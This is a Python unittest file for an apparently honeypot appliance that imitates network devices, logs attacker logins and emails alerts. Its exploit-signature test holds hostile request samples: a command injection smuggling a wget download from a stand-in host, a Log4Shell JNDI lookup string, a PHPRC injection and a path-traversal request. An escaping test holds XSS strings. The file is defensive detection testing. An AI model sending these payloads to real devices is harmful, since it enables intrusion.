"""Offline tests: no network, no root, no third-party packages.
Run: python3 -m unittest discover -s tests -v   (from the repo root, Python 3.11+)
"""
import asyncio
import json
import os
import shutil
import subprocess
import sys
import tempfile
import time
import tomllib
import unittest
import xml.etree.ElementTree as ET

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.join(HERE, "..", "rootfs", "opt", "flytrap"))
sys.path.insert(0, os.path.join(HERE, "..", "build"))

from flytrap import appliance, config  # noqa: E402
from flytrap.alerting import Aggregator, compress_ports  # noqa: E402
from flytrap.events import Event  # noqa: E402
from flytrap.services import ntlm, snmp  # noqa: E402

CFG = """
[appliance]
hostname = "UPS-03"
dns_servers = ["192.0.2.10"]
ntp_servers = ["192.0.2.10"]
[management]
interface = "nic1"
admin_ips = ["192.0.2.50/32"]
ssh_port = 22222
ssh_authorized_keys = ["ssh-ed25519 AAAAtest admin"]
[alerts]
recipients = ["sysadmin@example.invalid"]
sender = "flytrap@example.invalid"
quiet_seconds = 45
max_hold_seconds = 300
cooldown_seconds = 3600
[syslog]
host = "192.0.2.20"
[whitelist]
sources = ["192.0.2.60/32"]
snmp = ["192.0.2.70"]
[[interface]]
name = "nic1"
persona = "apc-ups"
address = "192.0.2.246/24"
gateway = "192.0.2.1"
mac = "00:c0:b7:11:22:33"
[[interface]]
name = "nic1.40"
persona = "hp-laserjet"
address = "198.51.100.250/24"
gateway = "198.51.100.1"
[[interface]]
name = "nic2"
persona = "vcenter"
address = "203.0.113.20/24"
gateway = "203.0.113.1"
"""


class FakeMailer:
    def __init__(self):
        self.sent = []

    async def send(self, subject, text, html):
        self.sent.append((subject, text, html))
        return True


def load_cfg(tmp):
    path = os.path.join(tmp, "flytrap.toml")
    with open(path, "w") as fh:
        fh.write(CFG)
    cfg = config.load(path, runtime_path="")
    cfg.state_dir = cfg.log_dir = tmp
    return cfg


class AggregatorTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.cfg = load_cfg(self.tmp)
        self.mailer = FakeMailer()
        ports = {("192.0.2.246", "tcp", 21), ("192.0.2.246", "tcp", 23), ("192.0.2.246", "tcp", 80),
                 ("192.0.2.246", "udp", 161)}
        self.agg = Aggregator(self.cfg, self.mailer, lambda d, p, n: (d, p, n) in ports)

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def run_tick(self, now):
        asyncio.run(self.agg.tick(now))

    def test_scan_plus_login_is_one_email(self):
        t0 = 1_000_000.0
        src = "192.0.2.253"
        for i, port in enumerate(range(1, 1001)):        # nmap top-1000-ish SYN sweep
            self.agg.add(Event("syn", src, dst_ip="192.0.2.246", dst_port=port, persona="apc-ups", ts=t0 + i * 0.01))
        self.agg.add(Event("connect", src, dst_ip="192.0.2.246", dst_port=21, service="ftp", persona="apc-ups", ts=t0 + 12))
        self.agg.add(Event("login", src, dst_ip="192.0.2.246", dst_port=21, service="ftp", persona="apc-ups",
                           username="anonymous", password="guest@", ts=t0 + 13))
        self.agg.add(Event("snmp", src, dst_ip="192.0.2.246", dst_port=161, proto="udp", service="snmp",
                           persona="apc-ups", username="private", detail={"community": "private", "pdu": "get",
                                                                         "oids": ["1.3.6.1.2.1.1.1.0"]}, ts=t0 + 14))
        for t in range(int(t0) + 15, int(t0) + 58, 5):    # still within quiet window: nothing yet
            self.run_tick(t)
        self.assertEqual(len(self.mailer.sent), 0)
        self.run_tick(t0 + 14 + 46)
        self.assertEqual(len(self.mailer.sent), 1)
        subject, text, html = self.mailer.sent[0]
        self.assertIn("192.0.2.253", subject)
        self.assertIn("port scan", subject)
        self.assertIn("apc-ups", text)
        self.assertIn("'anonymous'", text)
        self.assertIn("guest@", text)
        self.assertIn("private", text)
        self.assertIn("sweep of 1-1000 (1000 ports seen", text)
        self.assertIn("21/tcp, 23/tcp, 80/tcp, 161/udp", text)          # decoy services hit
        for t in range(int(t0) + 70, int(t0) + 3000, 30):  # cooldown, no new events: silence
            self.run_tick(t)
        self.assertEqual(len(self.mailer.sent), 1)

    def test_followup_digest_after_cooldown(self):
        t0 = 2_000_000.0
        self.agg.add(Event("connect", "10.1.1.1", dst_ip="192.0.2.246", dst_port=80, ts=t0))
        self.run_tick(t0 + 50)
        self.assertEqual(len(self.mailer.sent), 1)
        self.agg.add(Event("connect", "10.1.1.1", dst_ip="192.0.2.246", dst_port=23, ts=t0 + 100))
        for t in range(int(t0) + 200, int(t0) + 3600, 60):
            self.run_tick(t)
        self.assertEqual(len(self.mailer.sent), 1)       # in cooldown: no login, so it waits
        self.run_tick(t0 + 50 + 3600 + 1)
        self.assertEqual(len(self.mailer.sent), 2)
        self.assertIn("continued activity", self.mailer.sent[1][0])

    def test_login_during_cooldown_is_not_held_for_an_hour(self):
        t0 = 3_000_000.0
        self.agg.add(Event("connect", "10.1.1.2", dst_ip="192.0.2.246", dst_port=80, ts=t0))
        self.run_tick(t0 + 50)                            # first alert at t0+50
        self.assertEqual(len(self.mailer.sent), 1)
        self.agg.add(Event("login", "10.1.1.2", dst_ip="192.0.2.246", dst_port=80, service="http",
                           username="apc", password="apc", ts=t0 + 100))
        self.run_tick(t0 + 200)
        self.assertEqual(len(self.mailer.sent), 1)       # under login_followup_seconds since the first
        self.run_tick(t0 + 50 + 300)
        self.assertEqual(len(self.mailer.sent), 2)       # 5 minutes after the first, not an hour
        self.assertIn("continued activity", self.mailer.sent[1][0])
        # a brute force keeps going: still at most one email per 5 minutes
        for i in range(40):
            self.agg.add(Event("login", "10.1.1.2", dst_ip="192.0.2.246", dst_port=80, service="http",
                               username="admin", password=f"pw{i}", ts=t0 + 400 + i * 10))
        for t in range(int(t0) + 400, int(t0) + 1000, 15):
            self.run_tick(t)
        self.assertLessEqual(len(self.mailer.sent), 4)
        self.assertGreaterEqual(len(self.mailer.sent), 3)

    def test_html_is_escaped(self):
        t0 = 3_000_000.0
        self.agg.add(Event("login", "10.1.1.2", dst_ip="192.0.2.246", dst_port=23, service="telnet",
                           username="<script>alert(1)</script>", password="\"><img src=x>", ts=t0))
        self.run_tick(t0 + 60)
        html = self.mailer.sent[0][2]
        self.assertNotIn("<script>", html)
        self.assertNotIn("<img src=x>", html)

    def test_hourly_cap(self):
        self.cfg.alerts.max_emails_per_hour = 3
        t0 = 4_000_000.0
        for i in range(10):
            self.agg.add(Event("connect", f"10.9.9.{i}", dst_ip="192.0.2.246", dst_port=80, ts=t0))
        self.run_tick(t0 + 60)
        self.assertEqual(len(self.mailer.sent), 3)

    def test_compress_ports(self):
        self.assertEqual(compress_ports([80, 21, 22, 23, 443, 444]), "21-23, 80, 443-444")


class HubTests(unittest.TestCase):
    def test_whitelist_and_admin_not_emailed(self):
        from flytrap.events import Hub
        tmp = tempfile.mkdtemp()
        try:
            cfg = load_cfg(tmp)
            seen = []

            class A:
                def add(self, ev):
                    seen.append(ev)
            hub = Hub(cfg, A())
            hub.emit(Event("syn", "192.0.2.60", dst_ip="192.0.2.246", dst_port=21))     # scanner
            hub.emit(Event("syn", "192.0.2.50", dst_ip="192.0.2.246", dst_port=22222))  # admin ssh
            hub.emit(Event("udp", "192.0.2.10", dst_ip="192.0.2.246", dst_port=161))    # DNS server stray UDP
            hub.emit(Event("syn", "192.0.2.10", dst_ip="192.0.2.246", dst_port=3389))   # DNS server SYN: alerts
            hub.emit(Event("syn", "192.0.2.50", dst_ip="192.0.2.246", dst_port=23))     # admin touching a decoy
            self.assertEqual([e.src_ip for e in seen], ["192.0.2.10", "192.0.2.50"])
            self.assertEqual(seen[0].persona, "apc-ups")
        finally:
            shutil.rmtree(tmp, ignore_errors=True)

    def test_snmp_only_whitelist(self):
        from flytrap.events import Hub
        tmp = tempfile.mkdtemp()
        try:
            cfg = load_cfg(tmp)
            seen = []

            class A:
                def add(self, ev):
                    seen.append(ev)
            hub = Hub(cfg, A())
            hub.emit(Event("snmp", "192.0.2.70", dst_ip="192.0.2.246", dst_port=161, proto="udp"))  # print server
            hub.emit(Event("udp", "192.0.2.70", dst_ip="192.0.2.246", dst_port=161))                # its raw probe
            hub.emit(Event("login", "192.0.2.70", dst_ip="192.0.2.246", dst_port=80, username="apc"))
            hub.emit(Event("syn", "192.0.2.70", dst_ip="192.0.2.246", dst_port=445))
            hub.emit(Event("snmp", "192.0.2.71", dst_ip="192.0.2.246", dst_port=161, proto="udp"))  # not listed
            self.assertEqual([(e.kind, e.src_ip) for e in seen],
                             [("login", "192.0.2.70"), ("syn", "192.0.2.70"), ("snmp", "192.0.2.71")])
            with open(os.path.join(cfg.log_dir, "events.jsonl"), encoding="utf-8") as fh:
                first = json.loads(fh.readline())
            self.assertTrue(first["detail"]["whitelisted"])   # still logged, tagged
        finally:
            shutil.rmtree(tmp, ignore_errors=True)


class ProtocolTests(unittest.TestCase):
    def test_snmp_get_sysdescr(self):
        class Iface:
            name, label, device, ip = "nic1", "", "", "10.0.0.1"

        class Ctx:
            persona_name = "apc-ups"
            iface = Iface()
            fill = {"hostname": "UPS-03", "serial": "ZA1234", "fqdn": "x", "ip": ""}
            hub = type("H", (), {"emit": lambda self, ev, device="": events.append(ev)})()
        from flytrap.personas import PERSONAS
        Ctx.persona = PERSONAS["apc-ups"]
        events = []
        proto = snmp.SnmpProtocol(Ctx(), ["public"])
        out = []
        proto.transport = type("T", (), {"sendto": lambda self, d, a: out.append(d)})()
        vb = snmp.tlv(0x30, snmp.tlv(0x30, snmp.enc_oid("1.3.6.1.2.1.1.1.0") + snmp.tlv(0x05, b"")))
        pdu = snmp.tlv(0xA0, snmp.enc_int(1234) + snmp.enc_int(0) + snmp.enc_int(0) + vb)
        msg = snmp.tlv(0x30, snmp.enc_int(1) + snmp.tlv(0x04, b"public") + pdu)
        proto.datagram_received(msg, ("10.0.0.9", 5555))
        self.assertEqual(len(out), 1)
        self.assertIn(b"APC Web/SNMP Management Card", out[0])
        self.assertEqual(events[0].detail["community"], "public")
        # wrong community: logged, no reply
        msg2 = snmp.tlv(0x30, snmp.enc_int(1) + snmp.tlv(0x04, b"private") + pdu)
        proto.datagram_received(msg2, ("10.0.0.9", 5556))
        self.assertEqual(len(out), 1)
        self.assertEqual(events[1].detail["community"], "private")
        # getnext walk from the system root returns sysDescr
        pdu3 = snmp.tlv(0xA1, snmp.enc_int(7) + snmp.enc_int(0) + snmp.enc_int(0) +
                        snmp.tlv(0x30, snmp.tlv(0x30, snmp.enc_oid("1.3.6.1.2.1.1") + snmp.tlv(0x05, b""))))
        proto.datagram_received(snmp.tlv(0x30, snmp.enc_int(1) + snmp.tlv(0x04, b"public") + pdu3), ("10.0.0.9", 1))
        self.assertIn(b"APC Web", out[1])

    def test_oid_roundtrip(self):
        for oid in ("1.3.6.1.4.1.318.1.3.27", "1.3.6.1.2.1.1.3.0", "1.3.6.1.4.1.11.2.3.9.4.2.1.1.3.3.0"):
            enc = snmp.enc_oid(oid)
            self.assertEqual(snmp.dec_oid(snmp.parse_tlv(enc)[1]), oid)
        self.assertEqual(snmp.enc_int(128), b"\x02\x02\x00\x80")
        self.assertEqual(snmp.enc_int(0x80000000, 0x43), b"\x43\x05\x00\x80\x00\x00\x00")

    def test_ntlm_challenge_and_auth_parse(self):
        names = {"nb_domain": "CORP", "nb_computer": "FS-02", "dns_domain": "corp.local",
                 "dns_computer": "fs-02.corp.local"}
        ch = ntlm.challenge(names, 0xE2088297)
        self.assertTrue(ch.startswith(ntlm.NTLMSSP))
        self.assertIn("fs-02.corp.local".encode("utf-16-le"), ch)
        # build a minimal AUTHENTICATE
        import struct
        dom, user, ws = "CORP".encode("utf-16-le"), "jbloggs".encode("utf-16-le"), "LAPTOP7".encode("utf-16-le")
        nt = os.urandom(48)
        off = 72
        payload = dom + user + ws + nt
        hdr = (ntlm.NTLMSSP + struct.pack("<I", 3) +
               struct.pack("<HHI", 0, 0, off + len(payload)) +
               struct.pack("<HHI", len(nt), len(nt), off + len(dom) + len(user) + len(ws)) +
               struct.pack("<HHI", len(dom), len(dom), off) +
               struct.pack("<HHI", len(user), len(user), off + len(dom)) +
               struct.pack("<HHI", len(ws), len(ws), off + len(dom) + len(user)) +
               struct.pack("<HHI", 0, 0, off + len(payload)) + struct.pack("<I", 0xE2088215) + b"\x00" * 8)
        self.assertEqual(len(hdr), off)
        auth = ntlm.parse_authenticate(b"junk" + hdr + payload)
        self.assertEqual((auth["domain"], auth["user"], auth["workstation"], auth["ntlm"]),
                         ("CORP", "jbloggs", "LAPTOP7", "NTLMv2"))
        self.assertEqual(ntlm.describe(auth)[0], "CORP\\jbloggs")
        self.assertEqual(ntlm.spnego_init()[0], 0x60)


class ApplianceTests(unittest.TestCase):
    def setUp(self):
        self.root = tempfile.mkdtemp()
        os.makedirs(os.path.join(self.root, "etc/flytrap"))
        with open(os.path.join(self.root, "etc/flytrap/flytrap.toml"), "w") as fh:
            fh.write(CFG)
        appliance.ROOT = self.root
        self.nics = [("ens160", "/sys/devices/pci0000:00/0000:00:15.0/0000:03:00.0", "00:50:56:aa:00:01"),
                     ("ens192", "/sys/devices/pci0000:00/0000:00:16.0/0000:0b:00.0", "00:50:56:aa:00:02")]

    def tearDown(self):
        appliance.ROOT = "/"
        shutil.rmtree(self.root, ignore_errors=True)

    def read(self, rel):
        with open(os.path.join(self.root, rel)) as fh:
            return fh.read()

    def test_apply_renders(self):
        self.assertEqual(appliance.apply(boot=True, nics=self.nics), 0)
        rt = self.read("etc/flytrap/runtime.json")
        self.assertIn('"nic1.40": "ens160.40"', rt)
        self.assertIn('"nic2": "ens192"', rt)
        parent = self.read("etc/systemd/network/20-hp-ens160.network")
        self.assertIn("VLAN=ens160.40", parent)
        self.assertIn("MACAddress=00:c0:b7:11:22:33", parent)
        self.assertIn("Gateway=192.0.2.1", parent)
        vlan = self.read("etc/systemd/network/30-hp-ens160.40.network")
        self.assertIn("From=198.51.100.250/32", vlan)
        self.assertIn("Table=", vlan)
        self.assertIn("Id=40", self.read("etc/systemd/network/10-hp-ens160.40.netdev"))
        nft = self.read("etc/nftables.conf")
        self.assertIn('iifname != "ens160" drop', nft)
        self.assertIn("192.0.2.50/32", nft)
        self.assertIn("policy drop", nft)
        self.assertIn("udp dport 514", nft)
        sshd = self.read("etc/ssh/sshd_config.d/10-flytrap.conf")
        self.assertIn("Port 22222", sshd)
        self.assertIn("PasswordAuthentication no", sshd)
        self.assertIn("ssh-ed25519 AAAAtest", self.read("home/ftadmin/.ssh/authorized_keys"))
        issue = self.read("etc/issue")
        self.assertIn("no mail API key", issue)
        if shutil.which("nft") and os.geteuid() == 0:
            import pwd
            try:
                pwd.getpwnam("flytrap")
            except KeyError:   # dev box without the appliance user: check syntax with root instead
                nft = nft.replace('"flytrap", ', "")
            if not any(p.pw_name == "_apt" for p in pwd.getpwall()):
                nft = nft.replace('"_apt"', '"root"')
            chk = os.path.join(self.root, "nft-check.conf")
            with open(chk, "w") as fh:
                fh.write(nft)
            r = subprocess.run(["nft", "-c", "-f", chk], capture_output=True, text=True)
            self.assertEqual(r.returncode, 0, r.stderr)

    def test_ovf_properties_to_toml(self):
        props = appliance.props_from_ovf_xml("""<?xml version="1.0"?>
<Environment xmlns="http://schemas.dmtf.org/ovf/environment/1" xmlns:oe="http://schemas.dmtf.org/ovf/environment/1">
 <PropertySection>
  <Property oe:key="flytrap.persona" oe:value="hp-laserjet"/>
  <Property oe:key="flytrap.hostname" oe:value="PRN-07"/>
  <Property oe:key="flytrap.ip" oe:value="192.0.2.241/24"/>
  <Property oe:key="flytrap.gateway" oe:value="192.0.2.1"/>
  <Property oe:key="flytrap.dns" oe:value="192.0.2.10, 192.0.2.11"/>
  <Property oe:key="flytrap.extra_interfaces" oe:value="nic1.40,apc-ups,198.51.100.250/24,198.51.100.1,UPS-40;nic2,vcenter,203.0.113.20/24,203.0.113.1"/>
  <Property oe:key="flytrap.alert_to" oe:value="a@example.invalid,b@example.invalid"/>
  <Property oe:key="flytrap.syslog" oe:value="tcp://192.0.2.20:6514"/>
  <Property oe:key="flytrap.mail_api_key" oe:value="SG.test"/>
  <Property oe:key="flytrap.mail_provider" oe:value="brevo"/>
  <Property oe:key="flytrap.organisation" oe:value="Acme Widgets Ltd"/>
 </PropertySection>
</Environment>""")
        self.assertEqual(props["mail_api_key"], "SG.test")
        props.pop("mail_api_key")
        doc = tomllib.loads(appliance.to_toml(appliance.props_to_doc(props)))
        self.assertEqual(doc["interface"][0]["persona"], "hp-laserjet")
        self.assertEqual(doc["interface"][1]["name"], "nic1.40")
        self.assertEqual(doc["interface"][2]["persona"], "vcenter")
        self.assertEqual(doc["appliance"]["dns_servers"], ["192.0.2.10", "192.0.2.11"])
        self.assertEqual(doc["syslog"], {"host": "192.0.2.20", "port": 6514, "protocol": "tcp"})
        self.assertEqual(doc["alerts"]["recipients"], ["a@example.invalid", "b@example.invalid"])
        self.assertEqual(doc["alerts"]["provider"], "brevo")
        self.assertEqual(doc["appliance"]["organisation"], "Acme Widgets Ltd")
        self.assertNotIn("domain", doc["appliance"])          # left to derive from organisation
        self.assertNotIn("SG.test", appliance.to_toml(appliance.props_to_doc(props)))


class OvfTests(unittest.TestCase):
    def test_descriptor_is_valid_xml_with_properties(self):
        import make_ova
        xml = make_ova.ovf("Flytrap", "x-disk1.vmdk", 123, 8 << 30, "1.0.0")
        root = ET.fromstring(xml)
        ns = "{http://schemas.dmtf.org/ovf/envelope/1}"
        keys = [p.get(f"{ns}key") for p in root.iter(f"{ns}Property")]
        self.assertIn("flytrap.mail_api_key", keys)
        self.assertIn("flytrap.organisation", keys)
        self.assertIn("flytrap.persona", keys)
        pw = [p for p in root.iter(f"{ns}Property") if p.get(f"{ns}key") == "flytrap.mail_api_key"][0]
        self.assertEqual(pw.get(f"{ns}password"), "true")



class MailProviderTests(unittest.TestCase):
    MSG = {"subject": "S", "text": "T", "html": "<p>H</p>"}

    def alerts(self, provider, **kw):
        from flytrap.config import Alerts
        a = Alerts(provider=provider, recipients=["a@example.invalid", "b@example.invalid"],
                   sender="ft@mail.example.invalid", sender_name="Flytrap (Acme)")
        for k, v in kw.items():
            setattr(a, k, v)
        return a

    def build(self, provider, key="KEY", **kw):
        from flytrap import mailers
        a = self.alerts(provider, **kw)
        url = mailers.api_url(a)
        headers, body = mailers.PROVIDERS[provider].request(a, key, url, self.MSG)
        return url, headers, body

    def test_sendgrid(self):
        url, h, b = self.build("sendgrid")
        self.assertEqual(url, "https://api.sendgrid.com/v3/mail/send")
        self.assertEqual(h["Authorization"], "Bearer KEY")
        d = json.loads(b)
        self.assertEqual(len(d["personalizations"][0]["to"]), 2)
        self.assertFalse(d["tracking_settings"]["click_tracking"]["enable"])

    def test_brevo(self):
        url, h, b = self.build("brevo")
        self.assertEqual(url, "https://api.brevo.com/v3/smtp/email")
        self.assertEqual(h["api-key"], "KEY")
        d = json.loads(b)
        self.assertEqual(d["sender"]["email"], "ft@mail.example.invalid")
        self.assertEqual(d["htmlContent"], "<p>H</p>")

    def test_mailgun_eu_and_domain(self):
        import base64
        import urllib.parse
        url, h, b = self.build("mailgun", region="eu")
        self.assertEqual(url, "https://api.eu.mailgun.net/v3/mail.example.invalid/messages")
        self.assertEqual(base64.b64decode(h["Authorization"].split()[1]), b"api:KEY")
        form = urllib.parse.parse_qs(b.decode())
        self.assertEqual(form["to"], ["a@example.invalid", "b@example.invalid"])
        self.assertEqual(form["o:tracking"], ["no"])
        url2, _, _ = self.build("mailgun", mailgun_domain="mg.example.invalid")
        self.assertEqual(url2, "https://api.mailgun.net/v3/mg.example.invalid/messages")

    def test_postmark(self):
        url, h, b = self.build("postmark")
        self.assertEqual(url, "https://api.postmarkapp.com/email")
        self.assertEqual(h["X-Postmark-Server-Token"], "KEY")
        d = json.loads(b)
        self.assertEqual(d["To"], "a@example.invalid,b@example.invalid")
        self.assertEqual(d["TrackLinks"], "None")

    def test_resend(self):
        url, h, b = self.build("resend")
        self.assertEqual(url, "https://api.resend.com/emails")
        self.assertEqual(json.loads(b)["from"], '"Flytrap (Acme)" <ft@mail.example.invalid>')

    def test_mailjet_needs_pair(self):
        import base64
        url, h, b = self.build("mailjet", key="PUB:PRIV")
        self.assertEqual(base64.b64decode(h["Authorization"].split()[1]), b"PUB:PRIV")
        self.assertEqual(json.loads(b)["Messages"][0]["TrackClicks"], "disabled")
        with self.assertRaises(ValueError):
            self.build("mailjet", key="no-colon")

    def test_ses_sigv4(self):
        import datetime as dt
        from flytrap import mailers
        a = self.alerts("ses", region="eu-west-2")
        url = mailers.api_url(a)
        self.assertEqual(url, "https://email.eu-west-2.amazonaws.com/v2/email/outbound-emails")
        now = dt.datetime(2026, 12, 1, 12, 0, 0, tzinfo=dt.timezone.utc)
        h1, b1 = mailers.PROVIDERS["ses"].request(a, "AKIDEXAMPLE:SECRET", url, self.MSG, now=now)
        h2, _ = mailers.PROVIDERS["ses"].request(a, "AKIDEXAMPLE:SECRET", url, self.MSG, now=now)
        self.assertEqual(h1["Authorization"], h2["Authorization"])
        self.assertTrue(h1["Authorization"].startswith(
            "AWS4-HMAC-SHA256 Credential=AKIDEXAMPLE/20261201/eu-west-2/ses/aws4_request, "
            "SignedHeaders=content-type;host;x-amz-date, Signature="))
        self.assertEqual(h1["X-Amz-Date"], "20261201T120000Z")
        self.assertEqual(json.loads(b1)["Destination"]["ToAddresses"], ["a@example.invalid", "b@example.invalid"])

    def test_sigv4_matches_reference_algorithm(self):
        """Cross-check against an independent textbook construction of the SigV4 signature."""
        import datetime as dt
        import hashlib
        import hmac as _hmac
        from flytrap import mailers
        now = dt.datetime(2015, 8, 30, 12, 36, 0, tzinfo=dt.timezone.utc)
        secret = "wJalrXUtnFEMI/K7MDENG+bPxRfiCYEXAMPLEKEY"
        h = mailers.sigv4_headers("https://example.amazonaws.com/", b"", "AKIDEXAMPLE", secret,
                                  "us-east-1", "service", now)

        def sign(k, m):
            return _hmac.new(k, m.encode(), hashlib.sha256).digest()
        k = sign(sign(sign(sign(("AWS4" + secret).encode(), "20150830"), "us-east-1"), "service"), "aws4_request")
        canonical = ("POST\n/\n\ncontent-type:application/json\nhost:example.amazonaws.com\n"
                     "x-amz-date:20150830T123600Z\n\ncontent-type;host;x-amz-date\n" + hashlib.sha256(b"").hexdigest())
        sts = ("AWS4-HMAC-SHA256\n20150830T123600Z\n20150830/us-east-1/service/aws4_request\n"
               + hashlib.sha256(canonical.encode()).hexdigest())
        expected = _hmac.new(k, sts.encode(), hashlib.sha256).hexdigest()
        self.assertTrue(h["Authorization"].endswith("Signature=" + expected))

    def test_allow_hosts_follow_provider(self):
        doc = {"alerts": {"provider": "postmark"}, "appliance": {}}
        self.assertIn("mailapi4 api.postmarkapp.com", appliance.render_allow_hosts(doc))
        doc = {"alerts": {"provider": "ses", "region": "us-east-1"}, "appliance": {"apt_proxy": "http://x:3128"}}
        self.assertEqual(appliance.render_allow_hosts(doc).strip(), "mailapi4 email.us-east-1.amazonaws.com")

    def test_unknown_provider_flagged(self):
        problems = appliance.validate({"alerts": {"provider": "smtp"}, "interface": []}, {}, True)
        self.assertTrue(any("unknown" in p for p in problems))

    def test_bare_address_and_offnet_gateway_flagged(self):
        doc = {"interface": [
            {"name": "nic1", "persona": "apc-ups", "address": "192.0.2.190", "gateway": "192.0.2.254"},
            {"name": "nic2", "persona": "hp-laserjet", "address": "192.0.2.193/24", "gateway": "198.51.100.1"},
            {"name": "nic3", "persona": "synology-nas", "address": "192.0.2.194/24", "gateway": "192.0.2.254"}]}
        problems = appliance.validate(doc, {"nic1": "a", "nic2": "b", "nic3": "c"}, True)
        self.assertTrue(any("nic1" in p and "no prefix length" in p for p in problems))
        self.assertTrue(any("nic1" in p and "outside" in p for p in problems))
        self.assertTrue(any("nic2" in p and "outside" in p for p in problems))
        self.assertFalse(any(p.startswith("nic3") for p in problems))


class OrganisationTests(unittest.TestCase):
    def test_domains_derive_from_organisation(self):
        from flytrap.config import dns_from, netbios_from
        self.assertEqual(netbios_from("Acme Widgets Ltd"), "ACMEWIDGETS")
        self.assertEqual(dns_from("Acme Widgets Ltd"), "acmewidgets.local")
        self.assertEqual(netbios_from("The Very Long Organisation Name plc"), "VERYLONGORGANIS")

    def test_load_with_org_and_overrides(self):
        tmp = tempfile.mkdtemp()
        try:
            path = os.path.join(tmp, "c.toml")
            with open(path, "w") as fh:
                fh.write('[appliance]\norganisation = "Acme Widgets Ltd"\n[alerts]\nprovider = "resend"\n'
                         '[[interface]]\nname = "nic1"\npersona = "windows-server"\n'
                         '[[interface]]\nname = "nic2"\npersona = "linux-server"\n'
                         'domain = "WORKGROUP"\ndns_domain = "dmz.local"\n')
            cfg = config.load(path, runtime_path="")
            self.assertEqual((cfg.domain, cfg.dns_domain), ("ACMEWIDGETS", "acmewidgets.local"))
            self.assertEqual(cfg.alerts.sender_name, "Flytrap (Acme Widgets Ltd)")
            from flytrap.services.smb import names_for

            def ctx(iface):
                return type("C", (), {"cfg": cfg, "iface": iface, "fill": {"hostname": "FS02"}})()
            self.assertEqual(names_for(ctx(cfg.interfaces[0]))["nb_domain"], "ACMEWIDGETS")
            n2 = names_for(ctx(cfg.interfaces[1]))
            self.assertEqual((n2["nb_domain"], n2["dns_computer"]), ("WORKGROUP", "fs02.dmz.local"))
        finally:
            shutil.rmtree(tmp, ignore_errors=True)


class NewPersonaTests(unittest.TestCase):
    def ctx(self, persona):
        from flytrap.personas import PERSONAS
        iface = type("I", (), {"name": "nic1", "label": "", "device": "", "ip": "192.0.2.5",
                               "domain": "", "dns_domain": ""})()
        return type("C", (), {"persona": PERSONAS[persona], "persona_name": persona, "iface": iface,
                              "fill": {"hostname": "EDGE01", "serial": "ABC1234", "fqdn": "edge01.corp.local",
                                       "ip": "192.0.2.5"}})()

    def req(self, method, path, body=b"", headers=None):
        from flytrap.services.http import Request
        path, _, query = path.partition("?")
        return Request(method, path, query, "HTTP/1.1", headers or {}, body)

    def test_every_persona_has_valid_services(self):
        from flytrap.personas import PERSONAS
        from flytrap.services.http import SITES
        from flytrap.__main__ import TCP_HANDLERS
        for name, p in PERSONAS.items():
            self.assertIn(name, appliance.PERSONAS, name)
            for svc in p["services"]:
                if svc["type"] in ("http", "https"):
                    self.assertIn(svc["site"], SITES, f"{name}: site {svc['site']}")
                elif svc["type"] not in ("snmp", "ssh"):
                    self.assertIn(svc["type"], TCP_HANDLERS, f"{name}: {svc['type']}")
            if p.get("snmp"):
                snmp.build_mib(p, {"hostname": "X", "serial": "S"}, 0)

    def test_login_pages_render(self):
        from flytrap.services import http as h
        cases = [("zyxel-usg", "zyxel-usg", "/", "USG FLEX 100"),
                 ("unifi-controller", "unifi", "/manage", "UniFi Network"),
                 ("dell-idrac", "idrac", "/restgui/start.html", "iDRAC9"),
                 ("hpe-ilo", "ilo", "/", "iLO 5"),
                 ("juniper-srx", "jweb", "/", "J-Web"),
                 ("synology-nas", "synology-dsm", "/", "SYNO.SDS.Session")]
        for persona, site, path, text in cases:
            status, _, body = h.SITES[site](self.req("GET", path), self.ctx(persona), False)
            self.assertEqual(status, 200, persona)
            self.assertIn(text, body, persona)
        status, headers, _ = h.SITES["cisco-ios"](self.req("GET", "/"), self.ctx("cisco-switch"), False)
        self.assertEqual(status, 401)
        self.assertIn("Basic", headers["WWW-Authenticate"])

    def test_json_and_header_logins_captured(self):
        from flytrap.services.http import _extract_creds
        unifi = self.req("POST", "/api/login", b'{"username":"admin","password":"ubnt","remember":true}',
                         {"content-type": "application/json"})
        self.assertIn(("admin", "ubnt", "JSON login /api/login"), _extract_creds(unifi))
        ilo = self.req("POST", "/json/login_session",
                       b'{"method":"login","user_login":"Administrator","password":"hunter2"}', {})
        self.assertEqual(_extract_creds(ilo)[0][:2], ("Administrator", "hunter2"))
        idrac = self.req("POST", "/sysmgmt/2015/bmc/session", b"", {"user": "root", "password": "calvin"})
        self.assertEqual(_extract_creds(idrac)[0][:2], ("root", "calvin"))

    def test_synology_dsm_logins(self):
        from flytrap.services import http as h
        from flytrap.personas import serial_for
        ctx = self.ctx("synology-nas")
        # the DSM web UI POSTs a form; scripts often GET auth.cgi with the credentials in the URL
        form = self.req("POST", "/webapi/entry.cgi", b"api=SYNO.API.Auth&version=7&method=login"
                        b"&account=admin&passwd=Synology1", {"content-type": "application/x-www-form-urlencoded"})
        self.assertEqual(h._extract_creds(form)[0][:2], ("admin", "Synology1"))
        url = self.req("GET", "/webapi/auth.cgi?api=SYNO.API.Auth&version=3&method=login&account=root&passwd=x")
        self.assertEqual(h._extract_creds(url)[0], ("root", "x", "URL query /webapi/auth.cgi"))
        status, _, body = h.SITES["synology-dsm"](url, ctx, True)
        self.assertEqual((status, body), (200, h.SYNO_FAIL))
        status, _, body = h.SITES["synology-dsm"](self.req("GET", "/webapi/query.cgi?api=SYNO.API.Info"), ctx, False)
        self.assertIn("SYNO.API.Auth", body)
        self.assertEqual(h._extract_creds(self.req("GET", "/?lang=enu")), [])   # plain query: nothing captured
        self.assertRegex(serial_for("NAS01", "synology-nas"), r"^2\d\d0PDN\d{6}$")

    def test_exploit_signatures(self):
        from flytrap.services.http import exploit_signature
        zy = self.req("POST", "/ztp/cgi-bin/handler", b'{"command":"setWanPortSt","mtu":"; wget http://x/a"}')
        self.assertEqual(exploit_signature(zy)[0], "attempt")
        self.assertIn("CVE-2022-30525", exploit_signature(zy)[1])
        l4s = self.req("POST", "/api/login", b'{"username":"a","password":"b","remember":"${jndi:ldap://x/a}"}')
        self.assertEqual(exploit_signature(l4s)[0], "attempt")
        jw = self.req("GET", "/?PHPRC=/dev/fd/0")
        self.assertEqual(exploit_signature(jw), ("attempt", "Juniper J-Web PHPRC injection (CVE-2023-36845)"))
        fgt = self.req("GET", "/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession")
        self.assertEqual(exploit_signature(fgt)[0], "attempt")
